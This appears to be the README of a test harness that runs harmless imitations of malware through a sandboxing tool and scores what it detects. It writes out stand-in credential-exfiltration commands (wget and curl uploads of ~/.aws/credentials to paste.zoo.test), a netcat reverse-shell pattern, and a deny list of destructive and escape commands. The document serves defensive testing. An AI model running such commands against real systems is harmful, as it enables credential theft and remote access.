# Evil Zoo

A corpus of **harmless stand-ins for malicious code**, and a harness that runs every specimen
through [quarantine (`qt`)](../README.md) and scores what it caught. It is qt's regression suite
(the score may never drop) and its public proof (a scoreboard per isolation level).

Status: **Z0, Z1 done; Z2-T1, Z2-T2 done** (14 specimens: 8 credential theft, 6 exfiltration
channels): the specimen format, its JSON schema, `zoo validate`, the local sinks (`zoo sinks`),
`zoo selfcheck`, `zoo run` (qt + scoreboard), and the specimens in `specimens/`. The remaining specimens
follow the plan in
[docs/BUILD_PLAN.md](docs/BUILD_PLAN.md).

## Safety rules

Every specimen, no exceptions:

1. **No real harm, ever.** No real exploits, no real malware, no destructive actions outside the
   sandbox's own scratch dir. Behaviours are imitated just far enough to be observable.
2. **No real network targets.** Every "attacker" host is `*.zoo.test` or `*.invalid`, or one of
   the harness's local sinks. Benign specimens may also name package registries they list in
   `allow_hosts`.
3. **Bounded:** every loop, fork and fill states its cap in a comment next to it, within the
   limits: CPU burn ≤ 20 s, forks ≤ 50, disk ≤ 200 MB, other loops ≤ 1000 iterations or
   ≤ 300 s.
4. **Escape "attempts" are probes only:** they stat or open sensitive paths (Docker socket,
   `/proc/1/root`, cgroup `release_agent`, `/dev/kvm`, the cloud metadata address) and report
   what they could see. No exploit code.
5. Each specimen says what it imitates and why it's safe (`imitates` and `safety` in its
   `zoo.yaml`).

`zoo validate` enforces these statically (below). It can't see a hostname built at run time;
`zoo selfcheck` (Z1-T1) will check every name a specimen actually resolves.

## A specimen

```
specimens/<category>/<id>/
  zoo.yaml        what it imitates, why it's safe, how to run it, what qt must catch
  payload/        the repository qt runs (package.json, setup.py, Makefile, main.sh, ...)
  selfcheck.sh    proves the behaviour really happens, outside qt, against the local sinks
  README.md       optional
```

```yaml
id: cred-ssh-key-post
category: credential-theft
imitates: npm postinstall that reads ~/.ssh and POSTs it
safety: the key is qt's planted fake; the POST goes to exfil.zoo.test, which never resolves
ecosystem: npm
entry: npm install
expected:
  verdict: [malicious]               # acceptable qt verdicts: clean, suspicious, malicious
  must_detect:                       # each must appear in qt's report evidence
    - honeytoken_read: "~/.ssh/id_ed25519"
    - net_attempt: "exfil.zoo.test"
  severity_min: high
isolation: [vm, gvisor]              # default: both
timeout: 300                         # seconds, default 300
image: node:22-alpine                # zoo selfcheck's container; default: one per ecosystem
```

| Field | |
|---|---|
| `category` | `credential-theft`, `exfiltration`, `persistence`, `install-hook`, `resource-abuse`, `escape-probe`, `evasion`, `prompt-injection`, `benign`; must match the parent directory |
| `ecosystem` | `shell`, `python`, `npm`, `cargo`, `make`, `vscode` |
| `expected.must_detect` | items of one `{kind: value}`: `honeytoken_read`, `net_attempt`, `file_write`, `exec`, `persistence`, `resource` |
| `allow_hosts` | benign only: package registries (`pypi.org`, `files.pythonhosted.org`, `registry.npmjs.org`, `crates.io`, `index.crates.io`, `static.crates.io`) |

A benign specimen expects exactly `[clean]` and lists no evidence; every other one can never
accept `clean`. The full schema is [schema/zoo.schema.json](schema/zoo.schema.json).

Caps are comments next to the construct (within 3 lines):

```sh
for i in $(seq 1 40); do sleep 2 & done    # zoo-cap: forks=40
while true; do :; done                      # zoo-cap: cpu_seconds=20
dd if=/dev/zero of=./fill bs=1M count=200   # zoo-cap: disk_mb=200
```

## zoo validate

```console
$ zoo validate                 # ./specimens; or give trees or single specimen dirs
ok    credential-theft/cred-ssh-key-post
FAIL  exfiltration/paste-upload
      payload/shadow: files: symlinks are not allowed (one could point outside the specimen)
      zoo.yaml: schema: (top): Value error, a malicious stand-in can never accept 'clean'
      payload/upload.sh:3: host: "pastebin.com" is a real host: use *.zoo.test or *.invalid
      payload/upload.sh:2: cap: unbounded loop without a cap: add a comment `zoo-cap: iterations=N or zoo-cap: seconds=N or zoo-cap: cpu_seconds=N` within 3 lines
      payload/upload.sh:6: harmful: removes the root or home directory: specimens imitate, they don't do real harm (rules 1 and 4)
2 specimen(s): 1 ok, 1 failed
```

It checks, without running anything:

- **schema:** `zoo.yaml` against the model (unknown fields, wrong types, duplicate YAML keys,
  YAML tags), `id` and `category` matching the directory;
- **files:** the required layout; no symlinks (never followed), devices or fifos; text files
  only (UTF-8, ≤ 1 MiB each, ≤ 5 MiB and 500 files per specimen); `entry` stays in `payload/`;
- **hosts** (rule 2), in every file: URLs, `git@host:`, e-mail addresses, bare names with
  common public TLDs, and IPv4 addresses (allowed: loopback, `169.254.169.254`, the
  documentation ranges, and sinks given with `--sink-addr`);
- **caps** (rule 3) and **harmful commands** (rules 1 and 4: fork bombs, `rm -rf /` or `~`,
  `mkfs`, writes to devices, `/proc`, `/sys` or a cgroup `release_agent`, `nsenter`/`unshare`,
  `mount`, module loading, `ptrace`, Docker API calls), in files that run (not `.md`, `.txt`,
  `.yaml`).

Exit status: 0 all valid, 1 a specimen failed, 2 a path isn't a directory. `--json` prints the
results as JSON; `zoo schema` prints the JSON schema.

## zoo sinks

The local "attacker" servers. Specimens talk to them in `zoo selfcheck` (Z1-T1); inside qt they
are unreachable by design, so there a specimen's traffic shows up as attempts.

```console
$ zoo sinks --serve ./stage --log hits.jsonl
{"ready": true, "bind": "127.0.0.1", "answer": "127.0.0.1", "ports": {"dns": 5353, "http": 8080, "https": 8443, "shell": 4444, "stratum": 3333}, "log": "hits.jsonl"}
```

| Sink | Port | Plays | Does |
|---|---|---|---|
| DNS (UDP and TCP) | 5353 | the attacker's name server | `A` for every `*.zoo.test` → `--answer` (default the bind address); `TXT` → `zoo-sink`; everything else `NXDOMAIN`, logged with `reserved: false` |
| HTTP | 8080 | paste site, C2, package registry | by Host's first label or path: `paste.` / `/paste` (POST → `201 {"url": …}`), `c2.` / `/c2` (GET → `echo zoo-c2-ok`, POST → 204), `registry.` `npm.` `pypi.` / `/simple/` (empty metadata), `/files/NAME` (from `--serve DIR`) |
| HTTPS | 8443 | the same, over TLS | a self-signed certificate for `zoo.test` and `*.zoo.test` (made with openssl); the SNI is logged even when the client then refuses the certificate |
| reverse shell | 4444 | `nc -l` | sends `echo ZOO_REVSHELL_OK; exit` and logs what comes back |
| stratum | 3333 | a mining pool | answers `mining.subscribe`, `mining.authorize`, `mining.submit` and xmrig's `login`; logs each call (the wallet is the evidence) |

Every hit is one JSON line: `ts`, `sink`, `event`, `peer`, and what was asked (query name and
type; method, host, target, headers and body with its size and sha256, the first 64 KiB as text
or base64; what a shell sent back; each stratum call). Everything in a hit came from a
specimen: it is size-bounded and written with control characters escaped.

`--<sink>-port -1` turns a sink off, `0` picks a free port. The sinks listen on loopback unless
`--bind` says otherwise (in `zoo selfcheck`'s container network); they never act on what they
receive, and `/files/` serves only plain names that are regular files, never through a link.
`--duration N` stops after N seconds; otherwise Ctrl-C.

A reverse-shell specimen should use a non-interactive shell (`cat f | sh 2>&1 | nc … > f`):
`sh -i` without a terminal stops when it isn't in the foreground.

## zoo selfcheck

Proves each specimen's behaviour really happens, without qt, so that a specimen qt misses
counts as an evasion only when the behaviour is real. Needs Docker.

```console
$ zoo selfcheck -v tests/specimens
confirmed  credential-theft/zoo-aws-paste  (13.8 s, 3 hits)
broken     exfiltration/zoo-broken-dns  (5.0 s, 2 hits)
           selfcheck.sh exited 1: the behaviour was not seen
broken     exfiltration/zoo-real-name  (4.5 s, 5 hits)
           looked up real names (safety rule 2): github.com
confirmed  exfiltration/zoo-revshell  (4.8 s, 3 hits)
confirmed  install-hook/zoo-npm-postinstall  (6.3 s, 3 hits)
confirmed  persistence/zoo-bashrc  (4.9 s, 0 hits)
confirmed  resource-abuse/zoo-stratum  (4.7 s, 5 hits)
7 specimen(s): 2 broken, 5 confirmed
```

(`tests/specimens/` are the harness's own test specimens; two are broken on purpose.)

For each specimen, on its own:

1. a Docker network with no route out (`--internal`), and the sinks in a container on it
   (`python -m zoo.sinks`, standard library only) at `.2`, the only name server the
   specimen's containers see;
2. `entry`, in a throwaway container of the ecosystem's image (`alpine:3.22`,
   `python:3.12-alpine`, `node:22-alpine`, `rust:1-alpine`, `gcc:14-bookworm`; or the
   specimen's `image:`): your uid, no capabilities, no-new-privileges, a read-only root with a
   tmpfs `/tmp`, 1 GiB, 2 CPUs, 256 processes. `/work` is a copy of `payload/`; `$HOME` holds
   fake credentials (`~/.ssh/id_ed25519`, `~/.aws/credentials`, `~/.env`, `~/.npmrc`,
   `~/.kube/config`, ...) whose values are also in `$ZOO_FAKE_*`; npm, pip and cargo are
   told to stay offline;
3. `selfcheck.sh`, in the same kind of container with the same `/work` and `$HOME`, and the
   sinks' log at `$ZOO_SINK_LOG`.

| Status | |
|---|---|
| `confirmed` | `selfcheck.sh` exited 0 and the specimen looked up no real name |
| `broken` | `selfcheck.sh` failed or timed out, or the specimen looked up a name outside `*.zoo.test` / `*.invalid` / its `allow_hosts` (rule 2: the static checks can't see a name built at run time). Never counted as evaded |
| `invalid` | fails `zoo validate`; not run |
| `error` | Docker failed (an image pull, the network) |

An `entry` that runs past its `timeout` is killed and noted, not failed: a beacon may never
end. `--only ID` (repeatable), `--out FILE` / `--json` for the results, `-v` for a broken
specimen's output. Exit status 0 when every specimen is confirmed.

A typical `selfcheck.sh` is one `grep`:

```sh
#!/bin/sh
# the paste sink received the fake AWS key
grep -q "$ZOO_FAKE_AWS_KEY" "$ZOO_SINK_LOG"
```

## zoo run

Runs every specimen through qt, rules only, at each isolation level, and scores qt's report
against the specimen's `expected`. Needs qt and a running qtd (or `--host NAME` for a remote one).

```console
$ zoo selfcheck tests/specimens --out results/selfcheck.json
$ zoo run tests/specimens --selfcheck results/selfcheck.json
wrong_verdict gvisor   3.6 s  credential-theft/zoo-aws-paste  suspicious (accepts malicious)
                             net_attempt: paste.zoo.test (recorded, not in the report)
broken        gvisor         exfiltration/zoo-broken-dns
                             self-check: broken
missed        gvisor   2.6 s  exfiltration/zoo-revshell  clean (accepts malicious)
                             net_attempt: shell.zoo.test (recorded, not in the report)
caught        gvisor   2.6 s  persistence/zoo-bashrc  suspicious (accepts suspicious, malicious)
...
gvisor: caught 1/5 (20%), flagged 2/5
vm: caught 1/5 (20%), flagged 2/5
zoo: results in results/2026-12-02
```

One run is `qt run --isolation ISO --yes --offline --net=log --step-timeout <timeout>s
<payload> -- sh -c '<entry>'`, then `qt report --offline --json`, `qt events --json` and
`qt rm` (always). qt plans the repository as it would for anyone vetting it, so its setup
steps (`npm install`, `pip install .`, a top-level script) run before `entry`.

| Outcome | |
|---|---|
| `caught` | the verdict is one `expected.verdict` accepts, every `must_detect` item is cited by a finding, and the top finding is at least `severity_min` |
| `incomplete` | the verdict is accepted, but evidence or severity is missing |
| `missed` | qt said `clean` about a specimen that isn't benign |
| `wrong_verdict` | any other verdict outside `expected.verdict` (for a benign specimen, a false positive) |
| `broken` | not confirmed by `--selfcheck` results: not run, not scored |
| `invalid` / `error` | fails `zoo validate` / qt failed (the note says how) |

A `must_detect` item is **reported** only when an event that matches it is cited by a finding
of a fitting category (`honeytoken_read`: honeytoken or exfiltration; `net_attempt`:
exfiltration, network or miner; `persistence`: persistence; `resource`: miner; `file_write`,
`exec`: any). Otherwise the scoreboard says whether qt **recorded** it without reporting it, or
didn't record it at all: the difference between a rule to write and a sensor to build.

| `must_detect` | matches |
|---|---|
| `honeytoken_read: ~/.aws/credentials` | a honeytoken `read`, or a file `open`/`read`, of that path (`~/` is any home; globs work) |
| `net_attempt: exfil.zoo.test` | a DNS query for it or a subdomain; a connection with that SNI or HTTP Host (or that IP); a policy denial or honeytoken egress naming it |
| `file_write: /etc/cron.d/*` | a file `write`, `create`, `rename` (either side), `chmod`, `symlink` or `mkdir` |
| `persistence: ~/.bashrc` | the same, or an exec whose command line contains it (`crontab`) |
| `exec: node hook.js` | an exec whose command line contains it, or whose path is it |
| `resource: stratum` | any event mentioning it |

The results directory (default `results/<date>/`, `--out DIR`) holds `scores.json` (every
score plus, per isolation: detection, flagged, false positives, outcomes, median time to
verdict, detection per category), `scoreboard.md`, `scoreboard.html` (one file, no scripts)
and `runs/<isolation>/<category>/<id>/` with qt's output, report and events. Exit status 0
only when every scored run is caught.

Under qt the sinks are unreachable and `*.zoo.test` doesn't resolve, so the network part of a
specimen always fails: **touch the secret before the network call** (as real stealers do), or
qt never sees it read. `wget --post-file=~/.aws/credentials http://paste.zoo.test/` (and
`curl -F file=@~/.aws/credentials ...`) fails on DNS before opening the file. Read it first
(`secret=$(cat ~/.aws/credentials)`), then upload; see `exfil-paste-upload`.

The same limit shapes what qt can prove. Under qt only the DNS lookup itself leaves the
sandbox, so a secret carried *in* the lookup (`exfil-dns-tunnel`) is seen leaving, while one
in an HTTP body, header or URL is never sent: qt sees the read and the attempt, not the egress.

## Develop

Python 3.12+.

```sh
python3 -m venv .venv && . .venv/bin/activate
pip install -e ".[dev]"
ruff check . && ruff format --check . && mypy && pytest
zoo validate
zoo schema > schema/zoo.schema.json     # after changing src/zoo/model.py
```

CI runs the same (`.github/workflows/zoo.yml` in the qt repository).
